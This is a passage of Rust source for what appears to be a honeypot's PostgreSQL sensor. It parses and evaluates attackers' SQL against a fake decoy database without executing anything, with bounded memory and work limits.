//! What the PostgreSQL sensor answers after a login, and the `psql` client in the fake shell
//! prints: a small reader of the SQL that clients, scanners and miners send, over the made-up
//! portal ([`crate::decoy`]).
//!
//! Nothing is executed. Tables a connection makes, fills or drops are remembered for the rest of
//! it, in memory and bounded, because `COPY ... FROM PROGRAM`, the usual way to run a command from
//! PostgreSQL, is always followed by a look at the table it filled. The program is never run.
//!
//! An expression this cannot work out (a system function over a catalog that is not modelled) has
//! the type [`UNMODELLED`]: a condition made of it matches, and a result column of it is empty.

use std::net::IpAddr;
use std::sync::atomic::{AtomicUsize, Ordering};

use serde::{Deserialize, Serialize};

use crate::canary::Place;
use crate::decoy::{self, DATABASE};
use crate::etc;
use crate::fakefs::FakeFs;
use crate::persona;

pub const VERSION: &str = "14.13 (Ubuntu 14.13-0ubuntu0.22.04.1)";

/// Expressions one `SELECT` may list.
const MAX_COLUMNS: usize = 128;
/// Nested parentheses and subqueries.
const MAX_DEPTH: usize = 40;
/// Tables one connection may keep, and the bytes it may add to them.
const MAX_TABLES: usize = 32;
const MAX_ADDED: usize = 64 * 1024;
/// Bytes of cells one result may hold; the rows past it are left out.
const MAX_RESULT: usize = 256 * 1024;
/// Cursors one transaction may hold.
const MAX_CURSORS: usize = 2;
/// Work one message may ask for: an operand read is 1, a table built [`TABLE_WORK`], and text
/// copied or compared 1 for every 64 bytes. Subqueries run once a row, so nesting multiplies.
const MAX_WORK: usize = 60_000;
const TABLE_WORK: usize = 300;
/// Statements one message may hold.
const MAX_STATEMENTS: usize = 64;

pub const BOOL: u32 = 16;
pub const BYTEA: u32 = 17;
pub const NAME: u32 = 19;
pub const INT8: u32 = 20;
pub const INT2: u32 = 21;
pub const INT4: u32 = 23;
pub const TEXT: u32 = 25;
pub const OID: u32 = 26;
pub const FLOAT8: u32 = 701;
pub const VARCHAR: u32 = 1043;
pub const TIMESTAMP: u32 = 1114;
pub const TIMESTAMPTZ: u32 = 1184;
pub const NUMERIC: u32 = 1700;
/// The type of a bare string literal until something gives it one.
const UNKNOWN: u32 = 705;
/// Not a PostgreSQL type: see the module's text.
const UNMODELLED: u32 = 0;

/// `(oid, the type's own name, the name \d prints, other spellings)`.
const TYPES: &[(u32, &str, &str, &[&str])] = &[
    (BOOL, "bool", "boolean", &["boolean"]),
    (BYTEA, "bytea", "bytea", &[]),
    (NAME, "name", "name", &[]),
    (INT8, "int8", "bigint", &["bigint", "bigserial"]),
    (INT2, "int2", "smallint", &["smallint"]),
    (INT4, "int4", "integer", &["int", "integer", "serial"]),
    (TEXT, "text", "text", &[]),
    (OID, "oid", "oid", &[]),
    (114, "json", "json", &[]),
    (700, "float4", "real", &["real"]),
    (FLOAT8, "float8", "double precision", &["double", "float"]),
    (UNKNOWN, "unknown", "unknown", &[]),
    (869, "inet", "inet", &[]),
    (
        VARCHAR,
        "varchar",
        "character varying(255)",
        &["character", "char"],
    ),
    (1082, "date", "date", &[]),
    (TIMESTAMP, "timestamp", "timestamp without time zone", &[]),
    (TIMESTAMPTZ, "timestamptz", "timestamp with time zone", &[]),
    (NUMERIC, "numeric", "numeric(10,2)", &["decimal"]),
    (2205, "regclass", "regclass", &[]),
    (2950, "uuid", "uuid", &[]),
    (3802, "jsonb", "jsonb", &[]),
];

/// The type a name in SQL means.
pub fn type_oid(name: &str) -> Option<u32> {
    let name = name.to_ascii_lowercase();
    TYPES
        .iter()
        .find(|t| t.1 == name || t.3.contains(&name.as_str()))
        .map(|t| t.0)
}

fn type_name(oid: u32) -> &'static str {
    TYPES.iter().find(|t| t.0 == oid).map_or("text", |t| t.1)
}

fn type_title(oid: u32) -> &'static str {
    TYPES.iter().find(|t| t.0 == oid).map_or("text", |t| t.2)
}

pub type Row = Vec<Option<String>>;

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Column {
    pub name: String,
    pub kind: u32,
    /// Readable by name and left out of `*`: what a join would have brought.
    hidden: bool,
}

fn column(name: impl Into<String>, kind: u32) -> Column {
    Column {
        name: name.into(),
        kind,
        hidden: false,
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Failure {
    pub code: &'static str,
    pub text: String,
    /// Where in the statement's text, as a byte offset.
    pub at: Option<usize>,
}

fn failure(code: &'static str, text: impl Into<String>) -> Failure {
    Failure {
        code,
        text: text.into(),
        at: None,
    }
}

impl Failure {
    fn at(mut self, at: usize) -> Self {
        self.at = Some(at);
        self
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Reply {
    Done {
        tag: String,
        notice: Option<String>,
    },
    Rows {
        columns: Vec<Column>,
        rows: Vec<Row>,
        tag: String,
    },
    /// `COPY ... TO STDOUT`.
    CopyOut {
        columns: usize,
        rows: Vec<Row>,
    },
    /// `COPY ... FROM STDIN`: the client sends the rows next.
    CopyIn {
        table: String,
        columns: usize,
    },
    Empty,
    Failed(Failure),
}

fn done(tag: impl Into<String>) -> Reply {
    Reply::Done {
        tag: tag.into(),
        notice: None,
    }
}

#[derive(Debug, Clone, Copy, PartialEq)]
enum Kind {
    /// A word, in lower case, or `$1`.
    Word,
    /// A name in double quotes, never a keyword.
    Name,
    Text,
    Number,
    Symbol,
}

#[derive(Debug, Clone, PartialEq)]
struct Token {
    kind: Kind,
    text: String,
    from: usize,
    to: usize,
}

impl Token {
    fn is(&self, word: &str) -> bool {
        matches!(self.kind, Kind::Word | Kind::Symbol) && self.text == word
    }

    fn names(&self) -> bool {
        matches!(self.kind, Kind::Word | Kind::Name)
    }
}

/// Past the `*/` closing the comment opened at `from`; PostgreSQL nests them.
fn past_comment(b: &[u8], from: usize) -> usize {
    let (mut i, mut depth) = (from + 2, 1);
    while i < b.len() && depth > 0 {
        if b[i..].starts_with(b"*/") {
            depth -= 1;
            i += 2;
        } else if b[i..].starts_with(b"/*") {
            depth += 1;
            i += 2;
        } else {
            i += 1;
        }
    }
    i
}

fn tokens(sql: &str) -> Vec<Token> {
    let b = sql.as_bytes();
    let word = |c: u8| c.is_ascii_alphanumeric() || matches!(c, b'_' | b'$') || c >= 0x80;
    let operator = |c: u8| b"+-*/<>=~!@#%^&|`?".contains(&c);
    let mut out: Vec<Token> = Vec::new();
    let mut i = 0;
    while i < b.len() {
        let from = i;
        let rest = &b[i..];
        let c = b[i];
        let (kind, text, to) = if c.is_ascii_whitespace() {
            i += 1;
            continue;
        } else if rest.starts_with(b"--") {
            i += rest.iter().position(|&c| c == b'\n').unwrap_or(rest.len());
            continue;
        } else if rest.starts_with(b"/*") {
            i = past_comment(b, i);
            continue;
        } else if c == b'\''
            || c == b'"'
            || (matches!(c, b'e' | b'E') && rest.get(1) == Some(&b'\''))
        {
            let escapes = matches!(c, b'e' | b'E');
            let quote = if escapes { b'\'' } else { c };
            let mut j = i + 1 + usize::from(escapes);
            let mut text = Vec::new();
            while j < b.len() {
                if escapes && b[j] == b'\\' && j + 1 < b.len() {
                    text.push(match b[j + 1] {
                        b'n' => b'\n',
                        b't' => b'\t',
                        b'r' => b'\r',
                        other => other,
                    });
                    j += 2;
                } else if b[j] == quote && b.get(j + 1) == Some(&quote) {
                    text.push(quote);
                    j += 2;
                } else if b[j] == quote {
                    break;
                } else {
                    text.push(b[j]);
                    j += 1;
                }
            }
            let kind = if quote == b'"' {
                Kind::Name
            } else {
                Kind::Text
            };
            (kind, String::from_utf8_lossy(&text).into_owned(), j + 1)
        } else if c == b'$' && !rest.get(1).is_some_and(u8::is_ascii_digit) {
            // $tag$ ... $tag$
            let tag = rest[1..]
                .iter()
                .position(|&c| !(c.is_ascii_alphanumeric() || c == b'_'))
                .filter(|&n| rest[1 + n] == b'$')
                .map(|n| &sql[i..i + n + 2]);
            match tag {
                Some(tag) => {
                    let body = i + tag.len();
                    let end = sql[body..].find(tag).map_or(b.len(), |n| body + n);
                    (Kind::Text, sql[body..end].to_string(), end + tag.len())
                }
                None => (Kind::Symbol, "$".to_string(), i + 1),
            }
        } else if c.is_ascii_digit() {
            let n = rest
                .iter()
                .position(|c| !c.is_ascii_alphanumeric() && *c != b'.')
                .unwrap_or(rest.len());
            (Kind::Number, sql[i..i + n].to_string(), i + n)
        } else if word(c) {
            let n = rest.iter().position(|&c| !word(c)).unwrap_or(rest.len());
            (Kind::Word, sql[i..i + n].to_ascii_lowercase(), i + n)
        } else if operator(c) {
            let mut n = 1;
            while n < rest.len()
                && operator(rest[n])
                && !rest[n..].starts_with(b"--")
                && !rest[n..].starts_with(b"/*")
            {
                n += 1;
            }
            // `=-1` is two operators, `~-` one: PostgreSQL's own rule.
            while n > 1
                && matches!(rest[n - 1], b'+' | b'-')
                && !rest[..n].iter().any(|c| b"~!@#%^&|`?".contains(c))
            {
                n -= 1;
            }
            (Kind::Symbol, sql[i..i + n].to_string(), i + n)
        } else if rest.starts_with(b"::") {
            (Kind::Symbol, "::".to_string(), i + 2)
        } else {
            (Kind::Symbol, char::from(c).to_string(), i + 1)
        };
        let to = to.min(b.len());
        out.push(Token {
            kind,
            text,
            from,
            to,
        });
        i = to;
    }
    out
}

fn syntax(t: &[Token], at: usize, sql: &str) -> Failure {
    match t.get(at) {
        Some(token) => failure(
            "42601",
            format!(
                "syntax error at or near \"{}\"",
                sql.get(token.from..token.to).unwrap_or(&token.text)
            ),
        )
        .at(token.from),
        None => failure("42601", "syntax error at end of input").at(sql.len()),
    }
}

/// `SHOW` and `current_setting`.
const SETTINGS: &[(&str, &str)] = &[
    ("application_name", ""),
    ("archive_mode", "off"),
    ("client_encoding", "UTF8"),
    ("config_file", "/etc/postgresql/14/main/postgresql.conf"),
    ("data_directory", "/var/lib/postgresql/14/main"),
    ("datestyle", "ISO, MDY"),
    ("default_transaction_isolation", "read committed"),
    ("dynamic_library_path", "$libdir"),
    ("hba_file", "/etc/postgresql/14/main/pg_hba.conf"),
    ("is_superuser", "on"),
    ("lc_collate", "C.UTF-8"),
    ("listen_addresses", "*"),
    ("log_directory", "log"),
    ("max_connections", "100"),
    ("password_encryption", "md5"),
    ("port", "5432"),
    ("search_path", "\"$user\", public"),
    ("server_encoding", "UTF8"),
    ("server_version", VERSION),
    ("server_version_num", "140013"),
    ("shared_buffers", "128MB"),
    ("shared_preload_libraries", ""),
    ("ssl", "off"),
    ("standard_conforming_strings", "on"),
    ("statement_timeout", "0"),
    ("timezone", "Etc/UTC"),
    ("transaction_isolation", "read committed"),
    ("transaction_read_only", "off"),
    ("unix_socket_directories", "/var/run/postgresql"),
    ("wal_level", "replica"),
];

/// Catalogs that exist and hold nothing here. A plain join to one leaves no rows.
const BARE: &[&str] = &[
    "pg_aggregate",
    "pg_am",
    "pg_amop",
    "pg_amproc",
    "pg_attrdef",
    "pg_auth_members",
    "pg_available_extension_versions",
    "pg_available_extensions",
    "pg_cast",
    "pg_collation",
    "pg_constraint",
    "pg_conversion",
    "pg_cursors",
    "pg_db_role_setting",
    "pg_default_acl",
    "pg_depend",
    "pg_description",
    "pg_enum",
    "pg_event_trigger",
    "pg_file_settings",
    "pg_foreign_data_wrapper",
    "pg_foreign_server",
    "pg_foreign_table",
    "pg_group",
    "pg_hba_file_rules",
    "pg_index",
    "pg_indexes",
    "pg_inherits",
    "pg_init_privs",
    "pg_language",
    "pg_largeobject",
    "pg_largeobject_metadata",
    "pg_locks",
    "pg_matviews",
    "pg_opclass",
    "pg_operator",
    "pg_opfamily",
    "pg_partitioned_table",
    "pg_policies",
    "pg_policy",
    "pg_prepared_statements",
    "pg_proc",
    "pg_publication",
    "pg_publication_rel",
    "pg_range",
    "pg_replication_slots",
    "pg_rewrite",
    "pg_rules",
    "pg_seclabel",
    "pg_sequence",
    "pg_sequences",
    "pg_shdepend",
    "pg_shdescription",
    "pg_shseclabel",
    "pg_stat_database",
    "pg_stat_replication",
    "pg_statistic",
    "pg_statistic_ext",
    "pg_statistic_ext_data",
    "pg_stats",
    "pg_subscription",
    "pg_subscription_rel",
    "pg_timezone_names",
    "pg_transform",
    "pg_trigger",
    "pg_ts_config",
    "pg_ts_config_map",
    "pg_ts_dict",
    "pg_ts_parser",
    "pg_ts_template",
    "pg_user_mapping",
    "pg_user_mappings",
    "pg_views",
];

/// Words that end a table's alias or a select list.
const CLAUSES: &[&str] = &[
    "from",
    "where",
    "group",
    "having",
    "order",
    "limit",
    "offset",
    "fetch",
    "union",
    "except",
    "intersect",
    "for",
    "into",
    "window",
];
const JOINS: &[&str] = &[
    "join", "left", "right", "inner", "full", "cross", "natural", ",", "on", "using",
];

#[derive(Debug, Clone, Serialize, Deserialize)]
struct Table {
    database: String,
    name: String,
    columns: Vec<Column>,
    rows: Vec<Row>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Block {
    Idle,
    Open,
    Failed,
}

/// What a connection changed, as it is shared with the other sensors.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub(crate) struct Left {
    made: Vec<String>,
    gone: Vec<String>,
    own: Vec<Table>,
    dropped: Vec<String>,
}

/// What a connection changed: databases made and gone, its own tables, tables dropped.
type Changed = (Vec<String>, Vec<String>, Vec<Table>, Vec<String>);

/// Units of work left. One task holds a session at a time; it is atomic only so that a session can
/// be spent from through a shared reference and still move between threads.
#[derive(Debug)]
struct Work(AtomicUsize);

impl Clone for Work {
    fn clone(&self) -> Self {
        Self(AtomicUsize::new(self.0.load(Ordering::Relaxed)))
    }
}

/// One connection's view of the server.
#[derive(Debug, Clone)]
pub struct Session {
    reader: IpAddr,
    user: String,
    pub database: String,
    pid: u32,
    pub block: Block,
    /// Databases made and dropped on this connection.
    made: Vec<String>,
    gone: Vec<String>,
    /// The tables this connection changed or made, in place of the decoy's.
    own: Vec<Table>,
    dropped: Vec<String>,
    /// Counts the statements that changed any of the four lists above.
    changes: u64,
    /// Those lists as they were at `BEGIN`, for a `ROLLBACK`.
    before: Option<Box<Changed>>,
    /// `PREPARE`d statements, by name.
    prepared: Vec<(String, String)>,
    /// Open cursors: a name, and the rows not fetched yet.
    cursors: Vec<(String, Vec<Column>, Vec<Row>)>,
    /// What is left of [`MAX_WORK`].
    work: Work,
    added: usize,
}

/// A value while an expression is worked out.
#[derive(Debug, Clone, PartialEq)]
struct Val {
    v: Option<String>,
    kind: u32,
}

fn val(v: impl Into<String>, kind: u32) -> Val {
    Val {
        v: Some(v.into()),
        kind,
    }
}

const NOTHING: Val = Val {
    v: None,
    kind: UNMODELLED,
};

fn truth(b: bool) -> Val {
    val(if b { "t" } else { "f" }, BOOL)
}

impl Val {
    fn yes(&self) -> Option<bool> {
        self.v
            .as_deref()
            .map(|v| matches!(v, "t" | "true" | "on" | "1" | "yes"))
    }

    /// Whether a condition of this value keeps a row.
    fn keeps(&self) -> bool {
        self.kind == UNMODELLED || self.yes() == Some(true)
    }

    fn number(&self) -> Option<f64> {
        self.v.as_deref()?.trim().parse().ok()
    }
}

/// What an expression can see: a row and the statement's parameters.
struct Scope<'a> {
    columns: &'a [Column],
    row: Option<&'a Row>,
    /// Other tables are joined, so a name this one lacks may be theirs.
    joined: bool,
    params: &'a [Option<String>],
}

/// A reader of one expression at `t[at..]`.
struct Expr<'a> {
    s: &'a Session,
    sql: &'a str,
    t: &'a [Token],
    at: usize,
    depth: usize,
    scope: &'a Scope<'a>,
    /// The name PostgreSQL would give a column of the last operand read.
    label: Option<String>,
}

type Read<T> = Result<T, Failure>;

/// How tightly an infix operator binds; `None` for a token that is not one.
fn binds(t: &[Token], at: usize) -> Option<u8> {
    let token = t.get(at)?;
    Some(match (token.kind, token.text.as_str()) {
        (Kind::Word, "or") => 1,
        (Kind::Word, "and") => 2,
        (Kind::Word, "is" | "isnull" | "notnull") => 4,
        (Kind::Symbol, "=" | "<>" | "!=" | "<" | ">" | "<=" | ">=") => 5,
        (Kind::Word, "like" | "ilike" | "in" | "between" | "similar") => 6,
        (Kind::Word, "not")
            if t.get(at + 1).is_some_and(|n| {
                ["like", "ilike", "in", "between", "similar"].contains(&n.text.as_str())
            }) =>
        {
            6
        }
        (Kind::Word, "operator") => 7,
        (Kind::Symbol, "+" | "-") => 8,
        (Kind::Symbol, "*" | "/" | "%") => 9,
        (Kind::Symbol, op) if op.bytes().all(|c| b"+-*/<>=~!@#%^&|`?".contains(&c)) => 7,
        _ => return None,
    })
}

/// Past the bracket that closes the one opened at `at`.
fn past_bracket(t: &[Token], at: usize) -> usize {
    let mut depth = 0usize;
    for (i, token) in t.iter().enumerate().skip(at) {
        if token.is("(") || token.is("[") {
            depth += 1;
        } else if token.is(")") || token.is("]") {
            depth = depth.saturating_sub(1);
            if depth == 0 {
                return i + 1;
            }
        }
    }
    t.len()
}

/// The first token at bracket depth zero, from `at`, that `stop` accepts.
fn next_at_top(t: &[Token], at: usize, stop: impl Fn(&Token) -> bool) -> usize {
    let mut i = at;
    while i < t.len() && !stop(&t[i]) {
        i = if t[i].is("(") || t[i].is("[") {
            past_bracket(t, i)
        } else {
            i + 1
        };
    }
    i.min(t.len())
}

/// SQL `LIKE`.
fn like(v: &[char], p: &[char]) -> bool {
    let (mut i, mut j, mut star) = (0, 0, None);
    while i < v.len() {
        match p.get(j) {
            Some('%') => {
                star = Some((j, i));
                j += 1;
            }
            Some('_') => (i, j) = (i + 1, j + 1),
            Some('\\') if p.get(j + 1) == Some(&v[i]) => (i, j) = (i + 1, j + 2),
            Some(c) if *c == v[i] => (i, j) = (i + 1, j + 1),
            _ => match star {
                Some((s, at)) => {
                    star = Some((s, at + 1));
                    (i, j) = (at + 1, s + 1);
                }
                None => return false,
            },
        }
    }
    p[j..].iter().all(|c| *c == '%')
}

/// `value ~ pattern` for the patterns clients send: anchors, one group and alternatives. `None`
/// for any other.
fn matches(value: &str, pattern: &str) -> Option<bool> {
    let (start, p) = pattern
        .strip_prefix('^')
        .map_or((false, pattern), |p| (true, p));
    let (end, p) = p.strip_suffix('$').map_or((false, p), |p| (true, p));
    let p = p
        .strip_prefix('(')
        .and_then(|p| p.strip_suffix(')'))
        .unwrap_or(p);
    if p.contains(['(', ')', '[', '*', '+', '?', '.', '\\', '{', '^', '$']) {
        return None;
    }
    Some(p.split('|').any(|one| match (start, end) {
        (true, true) => value == one,
        (true, false) => value.starts_with(one),
        (false, true) => value.ends_with(one),
        (false, false) => value.contains(one),
    }))
}

fn compare(a: &str, b: &str) -> std::cmp::Ordering {
    match (a.parse::<f64>(), b.parse::<f64>()) {
        (Ok(x), Ok(y)) => x.total_cmp(&y),
        _ => a.cmp(b),
    }
}

impl<'a> Expr<'a> {
    fn peek(&self, word: &str) -> bool {
        self.t.get(self.at).is_some_and(|t| t.is(word))
    }

    fn take(&mut self, word: &str) -> bool {
        let found = self.peek(word);
        self.at += usize::from(found);
        found
    }

    fn need(&mut self, word: &str) -> Read<()> {
        if self.take(word) {
            Ok(())
        } else {
            Err(syntax(self.t, self.at, self.sql))
        }
    }

    /// The text of the statement up to and including this expression's tokens, for errors.
    fn expr(&mut self, min: u8) -> Read<Val> {
        if self.depth >= MAX_DEPTH {
            return Err(failure("54001", "stack depth limit exceeded"));
        }
        self.depth += 1;
        let read = self.operators(min);
        self.depth -= 1;
        read
    }

    fn operators(&mut self, min: u8) -> Read<Val> {
        let mut left = self.operand()?;
        while let Some(power) = binds(self.t, self.at).filter(|p| *p >= min) {
            left = self.infix(left, power)?;
            self.label = None;
        }
        Ok(left)
    }

    fn infix(&mut self, left: Val, power: u8) -> Read<Val> {
        let start = self.at;
        let mut op = self.t[self.at].text.clone();
        self.at += 1;
        if op == "is" {
            let not = self.take("not");
            let Some(what) = self.t.get(self.at).map(|t| t.text.clone()) else {
                return Err(syntax(self.t, self.at, self.sql));
            };
            self.at += 1;
            if what == "distinct" {
                self.need("from")?;
                let right = self.expr(power + 1)?;
                return Ok(truth((left.v != right.v) != not));
            }
            if left.kind == UNMODELLED {
                return Ok(NOTHING);
            }
            return Ok(truth(
                match what.as_str() {
                    "null" => left.v.is_none(),
                    "true" => left.yes() == Some(true),
                    "false" => left.yes() == Some(false),
                    _ => return Err(syntax(self.t, self.at - 1, self.sql)),
                } != not,
            ));
        }
        if matches!(op.as_str(), "isnull" | "notnull") {
            return Ok(truth(left.v.is_none() == (op == "isnull")));
        }
        let not = op == "not";
        if not {
            op = self.t[self.at].text.clone();
            self.at += 1;
        }
        if op == "operator" {
            // OPERATOR(pg_catalog.~)
            let end = past_bracket(self.t, self.at);
            op = end
                .checked_sub(2)
                .and_then(|i| self.t.get(i))
                .map_or_else(String::new, |t| t.text.clone());
            self.at = end;
        }
        if op == "in" {
            self.need("(")?;
            let mut found = Some(false);
            if self.peek("select") {
                let rows = self.subquery()?;
                found = rows.map(|rows| rows.iter().any(|r| r.first() == Some(&left.v)));
            } else {
                loop {
                    let one = self.expr(1)?;
                    if one.kind == UNMODELLED {
                        found = None;
                    } else if one.v == left.v && one.v.is_some() {
                        found = found.map(|_| true);
                    }
                    if !self.take(",") {
                        break;
                    }
                }
                self.need(")")?;
            }
            return Ok(match found {
                Some(found) if left.kind != UNMODELLED => truth(found != not),
                _ => NOTHING,
            });
        }
        if op == "between" {
            let low = self.expr(power + 1)?;
            self.need("and")?;
            let high = self.expr(power + 1)?;
            let (Some(v), Some(low), Some(high)) = (&left.v, &low.v, &high.v) else {
                return Ok(NOTHING);
            };
            return Ok(truth(
                (compare(v, low).is_ge() && compare(v, high).is_le()) != not,
            ));
        }
        if self.peek("any") || self.peek("all") || self.peek("some") {
            self.at = past_bracket(self.t, self.at + 1);
            return Ok(NOTHING);
        }
        let right = self.expr(power + 1)?;
        match op.as_str() {
            "and" => {
                return Ok(match (left.kind, right.kind) {
                    (UNMODELLED, _) => right,
                    (_, UNMODELLED) => left,
                    _ => truth(left.keeps() && right.keeps()),
                });
            }
            "or" => {
                return Ok(match (left.yes(), right.yes()) {
                    (Some(true), _) | (_, Some(true)) => truth(true),
                    _ if left.kind == UNMODELLED || right.kind == UNMODELLED => NOTHING,
                    _ => truth(false),
                });
            }
            _ => {}
        }
        if left.kind == UNMODELLED || right.kind == UNMODELLED {
            return Ok(NOTHING);
        }
        let (Some(a), Some(b)) = (&left.v, &right.v) else {
            return Ok(Val {
                v: None,
                kind: BOOL,
            });
        };
        let fold = |s: &str, on: bool| -> Vec<char> {
            if on {
                s.to_lowercase().chars().collect()
            } else {
                s.chars().collect()
            }
        };
        self.s.spend((a.len() + b.len()) / 64)?;
        let order = compare(a, b);
        Ok(match op.as_str() {
            "=" => truth(order.is_eq()),
            "<>" | "!=" => truth(order.is_ne()),
            "<" => truth(order.is_lt()),
            ">" => truth(order.is_gt()),
            "<=" => truth(order.is_le()),
            ">=" => truth(order.is_ge()),
            "like" | "ilike" | "similar" => {
                let on = op == "ilike";
                self.s.spend(a.len().saturating_mul(b.len()) / 64)?;
                truth(like(&fold(a, on), &fold(b, on)) != not)
            }
            "~" | "~*" | "!~" | "!~*" => {
                let found = if op.ends_with('*') {
                    matches(&a.to_lowercase(), &b.to_lowercase())
                } else {
                    matches(a, b)
                };
                found.map_or(NOTHING, |f| truth(f != op.starts_with('!')))
            }
            "||" => val(format!("{a}{b}"), TEXT),
            "+" | "-" | "*" | "/" | "%" => return self.arithmetic(&op, &left, &right, start),
            _ => NOTHING,
        })
    }

    fn arithmetic(&self, op: &str, left: &Val, right: &Val, start: usize) -> Read<Val> {
        let text = |v: &Val| v.v.clone().unwrap_or_default();
        let whole = |v: &Val| text(v).parse::<i64>();
        if let (Ok(a), Ok(b)) = (whole(left), whole(right)) {
            if b == 0 && matches!(op, "/" | "%") {
                return Err(failure("22012", "division by zero"));
            }
            let n = match op {
                "+" => a.checked_add(b),
                "-" => a.checked_sub(b),
                "*" => a.checked_mul(b),
                "/" => a.checked_div(b),
                _ => a.checked_rem(b),
            };
            let wide = left.kind == INT8 || right.kind == INT8;
            return match n {
                Some(n) if wide => Ok(val(n.to_string(), INT8)),
                Some(n) if i32::try_from(n).is_ok() => Ok(val(n.to_string(), INT4)),
                Some(_) => Err(failure("22003", "integer out of range")),
                None => Err(failure("22003", "bigint out of range")),
            };
        }
        if let (Some(a), Some(b)) = (left.number(), right.number()) {
            if b == 0.0 && matches!(op, "/" | "%") {
                return Err(failure("22012", "division by zero"));
            }
            let n = match op {
                "+" => a + b,
                "-" => a - b,
                "*" => a * b,
                "/" => a / b,
                _ => a % b,
            };
            return Ok(val(n.to_string(), NUMERIC));
        }
        if left.kind == TIMESTAMPTZ || right.kind == TIMESTAMPTZ {
            return Ok(NOTHING);
        }
        Err(failure(
            "42883",
            format!(
                "operator does not exist: {} {op} {}",
                type_name(left.kind),
                type_name(right.kind)
            ),
        )
        .at(self.t[start].from))
    }

    /// The rows of the subquery at `at`, past its closing bracket; `None` when it cannot be
    /// worked out here (it reads the outer row, or a catalog that is not modelled).
    fn subquery(&mut self) -> Read<Option<Vec<Row>>> {
        let end = next_at_top(self.t, self.at, |t| t.is(")"));
        let inner = &self.t[self.at..end];
        self.at = end;
        self.need(")")?;
        Ok(
            match self
                .s
                .select(self.sql, inner, self.scope.params, self.depth)
            {
                Ok((_, rows)) => Some(rows),
                Err(e) if matches!(e.code, "54001" | "57014") => return Err(e),
                Err(_) => None,
            },
        )
    }

    fn operand(&mut self) -> Read<Val> {
        let Some(token) = self.t.get(self.at) else {
            return Err(syntax(self.t, self.at, self.sql));
        };
        self.label = None;
        self.s.spend(1)?;
        let at = self.at;
        self.at += 1;
        let mut value = match token.kind {
            Kind::Text => val(&*token.text, UNKNOWN),
            Kind::Number => {
                let kind = if token.text.parse::<i32>().is_ok() {
                    INT4
                } else if token.text.parse::<i64>().is_ok() {
                    INT8
                } else if token.text.parse::<f64>().is_ok() {
                    NUMERIC
                } else {
                    return Err(syntax(self.t, at, self.sql));
                };
                val(&*token.text, kind)
            }
            Kind::Symbol => match token.text.as_str() {
                "(" if self.peek("select") || self.peek("with") => match self.subquery()? {
                    Some(rows) => Val {
                        v: rows
                            .into_iter()
                            .next()
                            .and_then(|r| r.into_iter().next().flatten()),
                        kind: TEXT,
                    },
                    None => NOTHING,
                },
                "(" => {
                    let inner = self.expr(1)?;
                    if self.peek(",") {
                        self.at = past_bracket(self.t, at);
                        NOTHING
                    } else {
                        self.need(")")?;
                        inner
                    }
                }
                "-" | "+" => {
                    let inner = self.expr(9)?;
                    self.label = None;
                    match (&inner.v, token.text.as_str()) {
                        (Some(v), "-") => match v.strip_prefix('-') {
                            Some(v) => val(v, inner.kind),
                            None => val(format!("-{v}"), inner.kind),
                        },
                        _ => inner,
                    }
                }
                _ => return Err(syntax(self.t, at, self.sql)),
            },
            Kind::Word | Kind::Name => self.word(at)?,
        };
        // Casts and the like bind tighter than any operator.
        loop {
            if self.take("::") {
                let kind = self.type_at()?;
                if self.label.is_none() {
                    self.label = Some(type_name(kind).to_string());
                }
                value = self.cast(value, kind)?;
            } else if self.peek("[") {
                self.at = past_bracket(self.t, self.at);
                value = NOTHING;
            } else if self.take("collate") {
                self.at += 1;
                while self.take(".") {
                    self.at += 1;
                }
            } else if self.peek("at") && self.t.get(self.at + 1).is_some_and(|t| t.is("time")) {
                self.at += 4;
            } else {
                return Ok(value);
            }
        }
    }

    /// The type named at `at`, with any length, `[]` and `WITH TIME ZONE` after it.
    fn type_at(&mut self) -> Read<u32> {
        let mut name = self
            .t
            .get(self.at)
            .filter(|t| t.names())
            .ok_or_else(|| syntax(self.t, self.at, self.sql))?;
        self.at += 1;
        while self.take(".") {
            name = self
                .t
                .get(self.at)
                .ok_or_else(|| syntax(self.t, self.at, self.sql))?;
            self.at += 1;
        }
        let mut kind = match type_oid(&name.text) {
            Some(kind) => kind,
            None if name.text.starts_with("reg") || name.text.starts_with("pg_") => TEXT,
            None if ["interval", "time", "xml", "cidr", "bit"].contains(&name.text.as_str()) => {
                TEXT
            }
            None => {
                return Err(
                    failure("42704", format!("type \"{}\" does not exist", name.text))
                        .at(name.from),
                );
            }
        };
        if self.peek("(") {
            self.at = past_bracket(self.t, self.at);
        }
        while self.peek("[") {
            self.at = past_bracket(self.t, self.at);
            kind = TEXT;
        }
        if self.take("precision") || self.take("varying") {
            if self.peek("(") {
                self.at = past_bracket(self.t, self.at);
            }
        } else if matches!(kind, TIMESTAMP) && (self.peek("with") || self.peek("without")) {
            if self.peek("with") {
                kind = TIMESTAMPTZ;
            }
            self.at += 3;
        }
        Ok(kind)
    }

    fn cast(&self, value: Val, kind: u32) -> Read<Val> {
        let Some(v) = &value.v else {
            return Ok(Val {
                v: None,
                kind: if value.kind == UNMODELLED {
                    UNMODELLED
                } else {
                    kind
                },
            });
        };
        let bad = |title: &str| {
            Err(failure(
                "22P02",
                format!("invalid input syntax for type {title}: \"{v}\""),
            ))
        };
        Ok(match kind {
            INT2 | INT4 | INT8 | OID => {
                if value.kind == BOOL {
                    return Ok(val(if v == "t" { "1" } else { "0" }, kind));
                }
                match v.trim().parse::<i64>() {
                    Ok(n) if kind == INT8 || i32::try_from(n).is_ok() || kind == OID => {
                        val(n.to_string(), kind)
                    }
                    Ok(_) => {
                        return Err(failure(
                            "22003",
                            format!("value \"{v}\" is out of range for type integer"),
                        ));
                    }
                    Err(_) => match v.parse::<f64>() {
                        Ok(n) if value.kind == NUMERIC => val(format!("{n:.0}"), kind),
                        _ => return bad(type_title(kind)),
                    },
                }
            }
            NUMERIC | FLOAT8 | 700 if v.trim().parse::<f64>().is_err() => {
                return bad(type_name(kind));
            }
            BOOL => match v.to_ascii_lowercase().as_str() {
                "t" | "true" | "on" | "yes" | "1" => truth(true),
                "f" | "false" | "off" | "no" | "0" => truth(false),
                _ => return bad("boolean"),
            },
            // A table's number, or its name.
            2205 => {
                self.s.spend(TABLE_WORK)?;
                match v.parse::<u32>() {
                    Ok(n) => val(
                        self.s
                            .relations()
                            .into_iter()
                            .find(|r| r.0 == n)
                            .map_or(v.clone(), |r| r.1),
                        TEXT,
                    ),
                    Err(_) => {
